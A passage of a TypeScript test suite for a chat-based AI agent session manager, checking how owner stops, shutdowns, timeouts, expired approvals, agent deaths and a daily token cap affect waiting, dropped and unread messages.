    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);

    // Alone, it leaves nothing behind: the death names no message, and starting afresh starts nothing.
    const alone = played(closing(), resume);
    assert.deepEqual(alone.send(fatal(false)), []);
    assert.deepEqual(waitingIds(alone), []);
    assert.deepEqual(said(alone.send(ended)), [
      {
        kind: 'agent_died',
        message: 'the process exited',
        lost: true,
        undelivered: 0,
        unread: 0,
        dropped: 0,
      },
    ]);
    assert.equal(alone.stage, 'failed');
    assert.deepEqual(alone.send(fresh), [
      { type: 'say', what: { kind: 'fresh_start' }, durable: false, mention: false },
    ]);
    assert.equal(alone.stage, 'dormant');
    assert.deepEqual(sent(alone.effects), ['m-1'], 'no agent was handed anything since the first turn');
  });

  it('stays where the conversation is not taken for lost: after a death that can be resumed, and while the session is being stopped', () => {
    // A death that can be resumed loses nothing.
    const resumable = played(closing(), resume, fatal(true));
    assert.deepEqual(resumable.state.died, { message: 'the process exited', lost: false });
    assert.deepEqual(waitingIds(resumable), [CONTINUE_ID]);

    // A session that is being stopped is told that it stopped, not that its agent died: the
    // conversation is not taken for lost, and the continue goes on with it.
    const stopped = played(stopping(), resume);
    assert.deepEqual(waitingIds(stopped), [CONTINUE_ID]);
    stopped.send(fatal(false));
    assert.equal(stopped.state.died, undefined);
    assert.deepEqual(waitingIds(stopped), [CONTINUE_ID]);
    assert.deepEqual(said(stopped.send(ended)), [stoppedWith(0)]);
    assert.equal(stopped.stage, 'queued');
    assert.deepEqual(of(stopped.send(granted), 'agent_open'), [
      { type: 'agent_open', resume: AGENT_SESSION },
    ]);
    assert.deepEqual(sent(stopped.send(opened)), [CONTINUE_ID]);
  });

  for (const [when, build, inputs, word] of BESIDE_THE_CONTINUE) {
    for (const behind of [[], ['m-8', 'm-9']]) {
      const beside = behind.length === 0 ? 'alone' : `with ${behind.length} replies of the owner behind it`;
      it(`is not counted where ${when}, and it waits ${beside}: the word names ${behind.length} messages`, () => {
        const play = build(behind);
        assert.equal(play.state.record.waiting.filter((waits) => waits.continuation === true).length, 1);
        assert.equal(play.state.record.waiting.at(0)?.id, CONTINUE_ID);
        const expected = word(behind.length);
        // One word is said, by the last of the inputs.
        assert.deepEqual(of(play.play(...inputs.slice(0, -1)), 'say'), []);
        const effect = only(of(play.send(inputs.at(-1) as SessionInput), 'say'), 'word');
        assert.deepEqual(effect.what, expected);
        // Kept across a restart wherever the word always is, or names a message of the owner that waits.
        const always = ['stopped', 'agent_died', 'open_failed', 'waiting_dropped'].includes(expected.kind);
        assert.equal(effect.durable, always, `${expected.kind}, durable`);
        assert.equal(invariantProblem(play.state), undefined);
      });
    }
  }

  it('is counted where the question is whether anything waits: a shutdown that finds it waiting says that it stopped the task, and one that finds nothing waiting says nothing', () => {
    // On its way to an agent, with no turn cut: the continue has not happened, and the owner is told.
    const waits = continued();
    assert.deepEqual(waits.send(stop('shutdown')), [
      { type: 'slot_release' },
      { type: 'activity_done', ended: 'interrupted' },
      { type: 'timer', name: 'tick', ms: null },
      {
        type: 'say',
        what: { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: 0, unread: 0 },
        durable: true,
        mention: true,
      },
    ]);
    // It stays in the record, at rest, for the continue button or the next message.
    assert.equal(waits.stage, 'dormant');
    assert.deepEqual(waitingIds(waits), [CONTINUE_ID]);
    assert.equal(waits.state.record.agentSessionId, AGENT_SESSION);

    // With nothing waiting and no turn cut, a shutdown has nothing to say.
    const nothing = played(closing(), stop('shutdown'));
    assert.deepEqual(said(nothing.send(ended)), []);
  });

  it('is what the continue button hands over where it stayed behind, once and to an agent that resumes the conversation, and what the next message is handed over behind', () => {
    // The continue button: nothing is added to what waits.
    const pressed = played(continued(), stop('shutdown'));
    assert.equal(words(pressed.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(pressed), [CONTINUE_ID]);
    assert.deepEqual(of(pressed.send(granted), 'agent_open'), [
      { type: 'agent_open', resume: AGENT_SESSION },
    ]);
    assert.deepEqual(sent(pressed.send(opened)), [CONTINUE_ID]);
    assert.deepEqual(waitingIds(pressed), []);

    // A reply: it waits behind the continue message, and the agent that resumes is handed both.
    const replied = played(continued(), stop('shutdown'));
    assert.equal(words(replied.send(reply('m-9'))), 'slot_request activity');
    assert.deepEqual(waitingIds(replied), [CONTINUE_ID, 'm-9']);
    assert.deepEqual(of(replied.send(granted), 'agent_open'), [
      { type: 'agent_open', resume: AGENT_SESSION },
    ]);
    assert.deepEqual(sent(replied.send(opened)), [CONTINUE_ID, 'm-9']);
    // The reply reached the agent while the turn ran that the continue message began: where that
    // turn is cut, it is the one message the agent may not have read.
    replied.send(stop('owner'));
    assert.deepEqual(said(replied.send(ended)), [
      { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 1 },
    ]);
  });

  it('is not counted by the cap of the day: the word names the messages of the owner that wait, and is kept across a restart for them alone', () => {
    const cap = LIMITS.dailyTokenCap;
    const capped = (kept: number, mention: boolean): SessionEffect => ({
      type: 'say',
      what: { kind: 'daily_cap', usedTokens: cap, capTokens: cap, kept },
      durable: kept > 0,
      mention,
    });
    // The agent has opened for the continue message alone, and for it with two replies.
    for (const behind of [[], ['m-8', 'm-9']]) {
      const play = played(continued(...behind), granted);
      play.tokensToday = cap;
      assert.deepEqual(of(play.send(opened), 'say'), [capped(behind.length, true)]);
      // What waits stays behind when the agent has ended, the continue message in front.
      play.send(ended);
      assert.equal(play.stage, 'dormant');
      assert.deepEqual(waitingIds(play), [CONTINUE_ID, ...behind]);
      // A continue on that day adds nothing and is told the same number; a reply is counted.
      assert.deepEqual(play.send(resume), [capped(behind.length, false)]);
      assert.deepEqual(play.send(reply('m-10')), [capped(behind.length + 1, false)]);
      assert.deepEqual(waitingIds(play), [CONTINUE_ID, ...behind, 'm-10']);
      // The next day the continue button hands all of it over, the continue message first.
      play.tokensToday = 0;
      play.play(resume, granted);
      assert.deepEqual(sent(play.send(opened)), [CONTINUE_ID, ...behind, 'm-10']);
    }
  });
});

/**
 * A stop for every reason that finds a session at rest, with and without messages waiting: how
 * many wait afterwards, and what is said. Only the owner and a thread that is gone take messages
 * back, and only the owner is answered: with the number of messages the stop took back, or that
 * nothing is running where it took none.
 */
const AT_REST: readonly [reason: StopReason, waiting: number, left: number, word: Saying | undefined][] = [
  ['owner', 0, 0, { kind: 'nothing_running' }],
  ['owner', 1, 0, { kind: 'waiting_dropped', count: 1 }],
  ['owner', 3, 0, { kind: 'waiting_dropped', count: 3 }],
  ['shutdown', 0, 0, undefined],
  ['shutdown', 3, 3, undefined],
  ['timeout', 3, 3, undefined],
  ['approval_expired', 3, 3, undefined],
  ['thread_gone', 0, 0, undefined],
  ['thread_gone', 3, 0, undefined],
];

describe('a stop that finds a session at rest', () => {
  /** A session at rest in `stage` in which `count` replies wait. */
  const atRest = (stage: 'dormant' | 'failed', count: number): Play => {
    const ids = Array.from({ length: count }, (_none, index) => `m-${index + 2}`);
    return stage === 'dormant' ? resting(...ids) : played(failed(), ...ids.map((id) => reply(id)));
  };

  for (const stage of ['dormant', 'failed'] as const) {
    for (const [reason, waiting, left, word] of AT_REST) {
      const says = word === undefined ? 'nothing is said' : `the owner is told ${word.kind}`;
      it(`${reason}, in a session that is ${stage} with ${waiting} waiting: ${left} wait afterwards, and ${says}`, () => {
        const play = atRest(stage, waiting);
        assert.equal(play.stage, stage);
        assert.equal(play.state.record.waiting.length, waiting);
        const effects = play.send(stop(reason));
        // The word about messages that were taken back is kept across a restart, as the record
        // without them is: one write holds both. Nobody is mentioned: the owner asked just now.
        const kept = word?.kind === 'waiting_dropped';
        assert.deepEqual(
          effects,
          word === undefined ? [] : [{ type: 'say', what: word, durable: kept, mention: false }],
        );
        assert.equal(play.state.record.waiting.length, left);
        assert.equal(play.stage, stage);
      });
    }
  }

  it('counts the message a task began with like any other that waits', () => {
    // The cap of the day kept a task from starting: its first message waits with a reply.
    const play = dormant();
    play.tokensToday = LIMITS.dailyTokenCap;
    play.play(begin(), reply('m-2'));
    assert.deepEqual(said(play.send(stop('owner'))), [{ kind: 'waiting_dropped', count: 2 }]);
  });

  it('says that nothing is running to a stop of the owner that finds an idle agent, which holds no message', () => {
    const play = idle();
    assert.deepEqual(play.state.record.waiting, []);
    assert.deepEqual(play.send(stop('owner')), [
      { type: 'say', what: { kind: 'nothing_running' }, durable: false, mention: false },
    ]);
    assert.equal(play.stage, 'idle');
  });

  it('answers a stop of the owner that finds messages waiting in any other stage once the session has come to rest, with what the stop took back', () => {
    // A session on its way to an agent, or one whose agent is closing, with a reply waiting. On
    // its way to its first agent the task had not begun: the stop cancels it, and the reply goes
    // with its first message. Where an agent knows the conversation, the task stopped, and the
    // reply is what the stop dropped.
    const stopped: Saying = { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 1, unread: 0 };
    const cancelled: Saying = { kind: 'cancelled_before_start', dropped: 1 };
    const builds: [where: string, build: () => Play, word: Saying][] = [
      ['queued', () => played(queued(), reply('m-2')), cancelled],
      ['opening', () => played(opening(), reply('m-2')), cancelled],
      ['closing', () => played(closing(), reply('m-2')), stopped],
      ['stopping', () => played(stopping(), reply('m-2')), stopped],
    ];
    for (const [where, build, word] of builds) {
      const play = build();
      const from = play.steps.length;
      play.send(stop('owner'));
      assert.deepEqual(waitingIds(play), [], where);
      if (play.state.agent === 'opening') play.send(opened);
      if (play.state.agent === 'closing') play.send(ended);
      const told = said(play.steps.slice(from).flatMap((step) => step.effects));
      assert.deepEqual(told, [word], where);
    }
  });
});

// ----------------------------------------------------------------------------- what a stop takes with it

/** A session at rest that knows a conversation: an agent ran for it before. */
function known(): Play {
  return new Play(recordOf({ agentSessionId: AGENT_SESSION }));
}

/** `play` after a stop of the owner and what the agent does about it: one that was opening opens, one that is closing ends. */
function stoppedByOwner(play: Play): Saying[] {
  const from = play.steps.length;
  play.send(stop('owner'));
  if (play.state.agent === 'opening') play.send(opened);
  if (play.state.agent === 'closing') play.send(ended);
  return said(play.steps.slice(from).flatMap((step) => step.effects));
}

/** The word of a stop of the owner that cut no turn and left nothing behind, with what it dropped. */
function stoppedWith(dropped: number): Saying {
  return { kind: 'stopped', reason: 'owner', undelivered: 0, dropped, unread: 0 };
}

/**
 * The word about an agent that died with `message` as its driver's text, where the conversation
 * can go on and the death took nothing with it: no message stays behind, none may be unread, and
 * no stop of the owner took one back.
 */
function diedOf(message: string): Extract<Saying, { kind: 'agent_died' }> {
  return { kind: 'agent_died', message, lost: false, undelivered: 0, unread: 0, dropped: 0 };
}

/**
 * Where a stop of the owner finds a session that is not at rest and has no turn in progress:
 * how the session came there, and what the stop says once it is done. With a conversation the
 * task stopped, and the word names every waiting message the stop dropped; without one nothing
 * of the task ever reached an agent, and the word says that it was cancelled before it began,
 * with the messages that went with its first.
 */
const WITHOUT_A_TURN_STOPPED: readonly [where: string, build: () => Play, word: Saying][] = [
  ['a new task that waits for a slot', queued, { kind: 'cancelled_before_start', dropped: 0 }],
  [
    'a new task that waits for a slot with two replies behind it',
    () => played(queued(), reply('m-2'), reply('m-3')),
    { kind: 'cancelled_before_start', dropped: 2 },
  ],
  ['a new task whose agent is being opened', opening, { kind: 'cancelled_before_start', dropped: 0 }],
  [
    'a new task whose agent is being opened, with a reply behind it',
    () => played(opening(), reply('m-2')),
    { kind: 'cancelled_before_start', dropped: 1 },
  ],
  [
    'a new task whose agent the cap of the day closes, with a reply behind it',
    () => {
      const capped = played(opening(), reply('m-2'));
      capped.tokensToday = LIMITS.dailyTokenCap;
      return played(capped, opened);
    },
    { kind: 'cancelled_before_start', dropped: 1 },
  ],
  [
    'a session whose conversation the owner dropped, while its agent closes',
    () => played(idle(), fresh),
    { kind: 'cancelled_before_start', dropped: 0 },
  ],
  [
    'a session whose conversation the owner dropped, with the first message of the next one waiting',
    () => played(idle(), fresh, reply('m-2')),
    { kind: 'cancelled_before_start', dropped: 0 },
  ],
  [
    'a reply that waits for a slot to go on with a conversation',
    () => played(known(), reply('m-2')),
    stoppedWith(1),
  ],
  [
    'three replies that wait for a slot to go on with a conversation',
    () => played(known(), reply('m-2'), reply('m-3'), reply('m-4')),
    stoppedWith(3),
  ],
  [
    'two replies whose agent is being opened to go on with a conversation',
    () => played(known(), reply('m-2'), granted, reply('m-3')),
    stoppedWith(2),
  ],
  ['an agent that closes after its turn, with nothing waiting', closing, stoppedWith(0)],
  [
    'an agent that closes after its turn, with two replies waiting',
    () => played(closing(), reply('m-2'), reply('m-3')),
    stoppedWith(2),
  ],
];

describe('a stop of the owner that finds no turn in progress', () => {
  for (const [where, build, word] of WITHOUT_A_TURN_STOPPED) {
    const says =
      word.kind === 'cancelled_before_start'
        ? `cancelled before it began, with ${word.dropped} other messages`
        : `stopped, with ${word.kind === 'stopped' ? word.dropped : 0} messages dropped`;
    it(`${where}: ${says}`, () => {
      const play = build();
      assert.equal(play.state.turn, undefined);
      const told = stoppedByOwner(play);
      assert.deepEqual(told, [word]);
      // The owner asked for it: nobody is mentioned, and the word is kept across a restart.
      const effect = only(of(play.effects, 'say').slice(-1), 'last word');
      assert.deepEqual([effect.durable, effect.mention], [true, false]);
      // What waited was taken back, and nothing starts by itself.
      assert.equal(play.stage, 'dormant');
      assert.deepEqual(waitingIds(play), []);
    });
  }

  it('says that a task was cancelled before it began only while the record knows no conversation', () => {
    for (const [where, build, word] of WITHOUT_A_TURN_STOPPED) {
      const conversation = build().state.record.agentSessionId !== undefined;
      assert.equal(word.kind === 'stopped', conversation, where);
    }
  });

  it('leaves a task that was cancelled before it began with nothing to continue: a later reply starts a task of its own', () => {
    const play = played(queued(), reply('m-2'));
    assert.deepEqual(stoppedByOwner(play), [{ kind: 'cancelled_before_start', dropped: 1 }]);
    assert.equal(play.state.record.agentSessionId, undefined);
    play.play(reply('m-9'), granted);
    assert.deepEqual(of(play.effects, 'agent_open').at(-1), { type: 'agent_open' });
    assert.deepEqual(sent(play.send(opened)), ['m-9']);
    assert.deepEqual(sent(play.effects), ['m-9']);
  });

  it('cancels the task that had not begun and goes on with a reply that arrives behind the stop', () => {
    const play = opening();
    play.play(stop('owner'), reply('m-2'), opened);
    const effects = play.send(ended);
    // The stop took the first message back. The reply came after it, and is a start of its own.
    assert.equal(
      words(effects),
      'stop:idle stop:turn stop:tick say:cancelled_before_start slot_release slot_request activity',
    );
    assert.deepEqual(said(effects), [{ kind: 'cancelled_before_start', dropped: 0 }]);
    assert.equal(play.stage, 'queued');
    play.send(granted);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);
  });

  it('says that the task stopped where a message stays behind that continuing would hand over', () => {
    // The agent cannot be opened, so nothing goes on by itself: the reply that arrived behind
    // the stop stays, and the continue button has something to continue with.
    const play = opening();
    play.play(stop('owner'), reply('m-2'));
    const effects = play.send({ type: 'open_failed', message: 'no such binary' });
    assert.deepEqual(said(effects), [
      { kind: 'stopped', reason: 'owner', undelivered: 1, dropped: 1, unread: 0 },
    ]);
    assert.deepEqual(waitingIds(play), ['m-2']);
    play.play(resume, granted);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);
  });

  it('says that the task stopped where the stop cut a turn, also before the agent has announced its conversation', () => {
    // The first message was handed over, and the agent has said nothing yet.
    const play = played(opening(), opened);
    assert.equal(play.stage, 'running');
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.deepEqual(stoppedByOwner(play), [stoppedWith(0)]);
  });

  it('is a shutdown where a shutdown overtakes it: what the owner took back stays taken back, and the shutdown names it, also where it has nothing else to say', () => {
    // Nothing waits and no turn was cut: the shutdown would say nothing of such a session. The
    // owner took two messages back, and hears that with the reason that ended things.
    const quiet = played(opening(), reply('m-2'), stop('owner'), stop('shutdown'), opened);
    assert.deepEqual(of(quiet.send(ended), 'say'), [
      {
        type: 'say',
        what: { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: 2, unread: 0 },
        durable: true,
        mention: true,
      },
    ]);
    assert.deepEqual(waitingIds(quiet), []);
    // A reply that arrived behind the stop of the owner stays behind the shutdown, which names
    // it and what the owner had taken back before.
    const behind = played(opening(), reply('m-2'), stop('owner'), reply('m-3'), stop('shutdown'), opened);
    assert.deepEqual(said(behind.send(ended)), [
      { kind: 'stopped', reason: 'shutdown', undelivered: 1, dropped: 2, unread: 0 },
    ]);
    assert.deepEqual(waitingIds(behind), ['m-3']);
  });
});

/**
 * A stop of the owner that meets a shutdown where no turn is in progress: how the session came
 * to be on its way to an agent, or to have an agent that closes, and how many messages of the
 * owner the stop takes back. A shutdown that cut no turn and leaves nothing waiting says nothing
 * of a session, except where the owner took a message back: then it says that it stopped the
 * task and names what the owner took back, which is the answer to the owner's stop.
 */
const MET_BY_A_SHUTDOWN: readonly [where: string, build: () => Play, taken: number][] = [
  ['a new task whose agent is being opened', opening, 1],
  [
    'a new task whose agent is being opened, with a reply behind it',
    () => played(opening(), reply('m-2')),
    2,
  ],
  [
    'two replies whose agent is being opened to go on with a conversation',
    () => played(known(), reply('m-2'), granted, reply('m-3')),
    2,
  ],
  ['an agent that closes after its turn, with nothing waiting', closing, 0],
  ['an agent that closes after its turn, with a reply waiting', () => played(closing(), reply('m-2')), 1],
  [
    'an agent that closes after its turn, with the continue message waiting alone',
    () => played(closing(), resume),
    0,
  ],
  [
    'an agent that closes after its turn, with the continue message and a reply waiting',
    () => played(closing(), resume, reply('m-2')),
    1,
  ],
  [
    'an agent the owner closed by starting afresh, with a reply waiting',
    () => played(idle(), fresh, reply('m-2')),
    1,
  ],
  ['an agent the cap of the day closes, with a reply waiting', cappedIdle, 1],
];

describe('what a stop of the owner dropped', () => {
  for (const [where, build, taken] of MET_BY_A_SHUTDOWN) {
    const says =
      taken > 0
        ? `the shutdown says that it stopped the task, with ${taken} dropped`
        : 'the shutdown says nothing';
    it(`is said by the shutdown that meets the stop, in ${where}: ${says}`, () => {
      // The stop of the owner comes first and the shutdown overtakes it, or the other way round.
      const orders: SessionInput[][] = [
        [stop('owner'), stop('shutdown')],
        [stop('shutdown'), stop('owner')],
      ];
      // An agent that was being opened opens and is closed again, or cannot be opened.
      const opens: SessionInput[] = [opened, { type: 'open_failed', message: 'no such binary' }];
      for (const stops of orders) {
        for (const open of opens) {
          const play = build();
          assert.equal(play.state.turn, undefined);
          const from = play.steps.length;
          play.play(...stops);
          assert.deepEqual(waitingIds(play), []);
          assert.deepEqual(play.state.stopping, { reason: 'shutdown', cutTurn: false, dropped: taken });
          if (play.state.agent === 'opening') play.send(open);
          if (play.state.agent === 'closing') play.send(ended);
          // One word, kept across a restart, that calls the owner: the reason is the shutdown.
          assert.deepEqual(
            play.steps.slice(from).flatMap((step) => of(step.effects, 'say')),
            taken === 0
              ? []
              : [
                  {
                    type: 'say',
                    what: { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: taken, unread: 0 },
                    durable: true,
                    mention: true,
                  },
                ],
          );
          assert.equal(play.stage, 'dormant');
          assert.equal(play.state.stopping, undefined);
        }
      }
    });
  }

  it('is counted over every stop of the owner while the stop is under way', () => {
    const play = stopping();
    play.play(reply('m-2'), stop('owner'), reply('m-3'), reply('m-4'), stop('owner'));
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: true, dropped: 3 });
    assert.deepEqual(waitingIds(play), []);
    assert.deepEqual(said(play.send(ended)), [stoppedWith(3)]);
  });

  it('is said with the reason the stop has, where the turn was being stopped for another one', () => {
    // The turn ran out of time and is being stopped. Two replies wait behind it, and the owner stops.
    const timed = running();
    timed.pass(LIMITS.turnTimeoutMs);
    timed.play(fire('turn'), reply('m-2'), reply('m-3'), stop('owner'));
    assert.deepEqual(timed.state.stopping, { reason: 'timeout', cutTurn: true, dropped: 2 });
    assert.deepEqual(sayOf(timed.send(ended), 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'timeout', undelivered: 0, dropped: 2, unread: 0 },
      durable: true,
      mention: true,
    });

    // So it is where the approval of the turn expired.
    const expired = waiting();
    expired.pass(LIMITS.approvalTtlMs);
    expired.play(fire(`expire:${approvalId(expired)}`), reply('m-2'), stop('owner'));
    assert.deepEqual(said(expired.send(ended)), [
      { kind: 'stopped', reason: 'approval_expired', undelivered: 0, dropped: 1, unread: 0 },
    ]);
  });

  it('does not count a message that arrives behind the stop: the session goes on with it', () => {
    const play = stopping();
    play.play(reply('m-2'), stop('owner'), reply('m-3'));
    const effects = play.send(ended);
    assert.deepEqual(said(effects), [stoppedWith(1)]);
    assert.equal(play.stage, 'queued');
    assert.deepEqual(waitingIds(play), ['m-3']);
  });

  it('is nothing for a stop that takes nothing back: a shutdown, the turn limit, an approval that expired', () => {
    for (const reason of ['shutdown', 'timeout', 'approval_expired'] as const) {
      const play = played(known(), reply('m-2'), reply('m-3'));
      const effects = play.send(stop(reason));
      assert.deepEqual(
        said(effects),
        [{ kind: 'stopped', reason, undelivered: 2, dropped: 0, unread: 0 }],
        reason,
      );
      assert.deepEqual(waitingIds(play), ['m-2', 'm-3'], reason);
    }
  });

  it('is not said in a thread that is gone, where the messages go without a word', () => {
    const play = played(known(), reply('m-2'), granted, stop('owner'), threadGone, opened);
    assert.deepEqual(play.state.stopping, { reason: 'thread_gone', cutTurn: false, dropped: 1 });
    assert.deepEqual(said(play.send(ended)), []);
  });
});

/** A turn in progress that was handed `count` messages while it ran. */
function handedTurn(count: number, build: () => Play = running): Play {
  const play = build();
  for (let index = 0; index < count; index += 1) play.send(reply(`m-h${index + 1}`));
  return play;
}

/**
 * Every way a turn is cut that was handed two messages while it ran: what cuts it and how it
 * ends, and the words that are said from there until the session is at rest. The word about the
 * end names both as unread, also where the turn ended by itself while it was being stopped: the
 * interrupt drops what the agent had not taken in, and no end of the turn tells.
 */
const HANDED: readonly [how: string, inputs: () => SessionInput[], kinds: string[]][] = [
  [
    'the owner stops it and the interrupt ends it',
    () => [stop('owner'), turnEnd('interrupted'), ended],
    ['stopped:owner'],
  ],
  [
    'the owner stops it and the agent is gone without ending it',
    () => [stop('owner'), ended],
    ['stopped:owner'],
  ],
  [
    'the owner stops it and the driver kills the agent',
    () => [stop('owner'), fatal(true), ended],
    ['stopped:owner'],
  ],
  ['a shutdown stops it', () => [stop('shutdown'), turnEnd('interrupted'), ended], ['stopped:shutdown']],
  [
    'it has worked for the turn limit',
    () => [stop('timeout'), turnEnd('interrupted'), ended],
    ['stopped:timeout'],
  ],
  [
    'its approval expired',
    () => [stop('approval_expired'), turnEnd('interrupted'), ended],
    ['stopped:approval_expired'],
  ],
  ['its agent dies', () => [fatal(true), ended], ['agent_died']],
  ['its agent dies and the conversation is lost', () => [fatal(false), ended], ['agent_died']],
  ['the stream of its agent ends', () => [ended], ['agent_died']],
  [
    'the owner stops it, and it completes all the same and announces no other turn',
    () => [stop('owner'), text('done'), completed, ended],
    ['answer', 'stopped:owner'],
  ],
  [
    'the owner stops it, and it fails by itself and announces no other turn',
    () => [stop('owner'), turnEnd('failed'), ended],
    ['stopped:owner'],
  ],
  [
    'the owner stops it, and it reaches a limit of the agent all the same and announces no other turn',
    () => [stop('owner'), turnEnd('limit'), ended],
    ['stopped:owner'],
  ],
  [
    'it has worked for the turn limit, and it completes all the same and announces no other turn',
    () => [stop('timeout'), text('done'), completed, ended],
    ['answer', 'stopped:timeout'],
  ],
  [
    'the owner stops it, and it completes all the same and announces a turn that the interrupt keeps from coming',
    () => [stop('owner'), text('done'), turnEnd('completed', { more: true }), ended],
    ['answer', 'stopped:owner'],
  ],
  [
    'the owner stops it, and the interrupt ends it while it announces another turn',
    () => [stop('owner'), turnEnd('interrupted', { more: true }), ended],
    ['stopped:owner'],
  ],
  [
    'the owner stops it, and it ends in a way that is none of the known ones',
    () => [stop('owner'), turnEnd(untyped('exploded')), ended],
    ['stopped:owner'],
  ],
];

describe('messages that were handed to the agent while a turn ran', () => {
  it('are counted by the turn, after the one that began it', () => {
    // A hand-over of one message: that message begins the turn, and nothing is behind it.
    const play = played(opening(), opened);
    assert.equal(play.state.turn?.handed, 0);
    assert.equal(words(play.send(reply('m-2'))), 'agent_send');
    assert.equal(play.state.turn?.handed, 1);
    play.send(begin('m-3'));
    assert.equal(play.state.turn?.handed, 2);
    // Only what is handed to the agent counts: a continue does nothing while a turn runs.
    play.send(resume);
    assert.equal(play.state.turn?.handed, 2);
    // So it is with the message that begins a turn of an agent that was idle.
    const again = idle();
    again.send(reply('m-2'));
    assert.equal(again.state.turn?.handed, 0);
  });

  it('are counted from a hand-over as well: the first message begins the turn, and the others reach the agent while it runs', () => {
    // Three messages waited for the agent. The agent takes the two behind the first in where a
    // step of the turn ends, so a turn that is cut may have ended before it read them.
    const handedOver = (): Play => played(opening(), reply('m-2'), reply('m-3'), opened);
    assert.equal(handedOver().state.turn?.handed, 2);

    const stopped = handedOver();
    stopped.play(stop('owner'), turnEnd('interrupted'));
    assert.deepEqual(said(stopped.send(ended)), [{ ...stoppedWith(0), unread: 2 }]);

    const died = handedOver();
    assert.deepEqual(said(died.play(fatal(true), ended)), [{ ...diedOf('the process exited'), unread: 2 }]);

    // A message that arrives while the turn runs is one more.
    const joined = handedOver();
    joined.send(reply('m-4'));
    assert.deepEqual(said(joined.send(ended)), [{ ...diedOf(''), unread: 3 }]);

    // A turn that ends by itself took them, or announces a turn that begins with them: nothing
    // is said of them, and the turn behind it counts from zero.
    const done = handedOver();
    for (const saying of said(done.play(text('done'), turnEnd('completed', { more: true })))) {
      assert.equal('unread' in saying, false, saying.kind);
    }
    assert.equal(done.stage, 'running');
    assert.equal(done.state.turn?.handed, 0);
  });

  it('are not counted where the message is not handed to the agent: it answers a request, or it waits', () => {
    const asked = waiting();
    asked.send(reply('m-2', 'use the other file'));
    assert.equal(asked.stage, 'running');
    assert.equal(asked.state.turn?.handed, 0);

    const cut = stopping();
    cut.send(reply('m-2'));
    assert.equal(cut.state.turn?.handed, 0);
    assert.deepEqual(waitingIds(cut), ['m-2']);
  });

  for (const [how, inputs, kinds] of HANDED) {
    it(`when ${how}: 2 are named as unread`, () => {
      const play = handedTurn(2);
      const effects = play.play(...inputs());
      const sayings = said(effects);
      assert.deepEqual(
        sayings.map((saying) => (saying.kind === 'stopped' ? `stopped:${saying.reason}` : saying.kind)),
        kinds,
      );
      const last = sayings.at(-1);
      assert.ok(last?.kind === 'stopped' || last?.kind === 'agent_died');
      assert.equal(last.unread, 2);
      assert.equal(play.state.unread, undefined, 'what the agent left behind is cleared');
    });
  }

  it('are named where a turn that is being stopped ends by itself: an end that announces no other turn does not say that the agent took them', () => {
    // The interrupt that stops the turn drops what the agent was handed and had not taken in. A
    // turn that ends by itself just then reports what a turn reports that took everything.
    for (const outcome of ['completed', 'failed', 'limit'] as const) {
      const play = handedTurn(2);
      play.play(stop('owner'), turnEnd(outcome));
      assert.equal(play.stage, 'closing', outcome);
      assert.equal(play.state.unread, 2, outcome);
      assert.deepEqual(said(play.send(ended)), [{ ...stoppedWith(0), unread: 2 }], outcome);
    }
    // A turn that was handed nothing meanwhile leaves nothing unread, however it ends.
    const alone = running();
    alone.play(stop('owner'), completed);
    assert.equal(alone.state.unread, undefined);
    assert.deepEqual(said(alone.send(ended)), [stoppedWith(0)]);
  });

  it('are remembered from the end of the turn that was cut until the agent has ended', () => {
    const stopped = handedTurn(3);
    stopped.send(stop('owner'));
    // The turn is still in progress: it may yet end by itself.
    assert.equal(stopped.state.unread, undefined);
    stopped.send(turnEnd('interrupted'));
    assert.equal(stopped.state.unread, 3);
    assert.equal(stopped.stage, 'closing');

    const died = handedTurn(1);
    died.send(fatal(true));
    assert.equal(died.state.unread, 1);
    assert.deepEqual(died.state.died, { message: 'the process exited', lost: false });
    // A stop that follows a death and finds nothing waiting changes nothing about it.
    died.send(stop('owner'));
    assert.deepEqual(said(died.send(ended)), [{ ...diedOf('the process exited'), unread: 1 }]);
  });

  it('are not named for a turn that nothing stopped and that ended by itself, and the turn behind it counts anew', () => {
    // The turn ends by itself with no interrupt under way: it took the message, or it announces a turn for it.
    for (const end of [
      completed,
      turnEnd('completed', { more: true }),
      turnEnd('failed'),
      turnEnd('limit'),
    ]) {
      const play = handedTurn(2);
      const effects = play.send(end);
      for (const saying of said(effects)) assert.equal('unread' in saying, false, saying.kind);
      // Whatever follows it is a turn of its own: stopped, it names nothing of the one before.
      if (play.stage === 'idle') play.send(reply('m-9'));
      assert.equal(play.state.turn?.handed, 0);
      play.play(stop('owner'), turnEnd('interrupted'));
      assert.deepEqual(said(play.send(ended)), [stoppedWith(0)]);
    }
  });

  it('are named with a turn that waits for the owner when its approval expires', () => {
    const play = handedTurn(2);
    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
    play.pass(LIMITS.approvalTtlMs);
    play.play(fire(`expire:${approvalId(play)}`), turnEnd('interrupted'));
    assert.deepEqual(sayOf(play.send(ended), 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'approval_expired', undelivered: 0, dropped: 0, unread: 2 },
      durable: true,
      mention: true,
    });
  });

  it('are named with a turn that ran into its limit when the timer fires by itself', () => {
    const play = running({ timing: 'fire' });
    play.send(reply('m-2'));
    play.pass(LIMITS.turnTimeoutMs);
    assert.equal(play.stage, 'closing');
    assert.deepEqual(said(play.play(turnEnd('interrupted'), ended)), [
      { kind: 'stopped', reason: 'timeout', undelivered: 0, dropped: 0, unread: 1 },
    ]);
  });

  it('are named beside the messages that wait and the ones a stop dropped, each with its own number', () => {
    // One message was handed to the agent in the middle of the turn. The turn is stopped by a
    // shutdown; two replies arrive meanwhile, the owner stops and takes them back, and a third
    // arrives behind that stop.
    const play = handedTurn(1);
    play.play(
      stop('shutdown'),
      reply('m-2'),
      reply('m-3'),
      stop('owner'),
      reply('m-4'),
      turnEnd('interrupted'),
    );
    assert.deepEqual(said(play.send(ended)), [
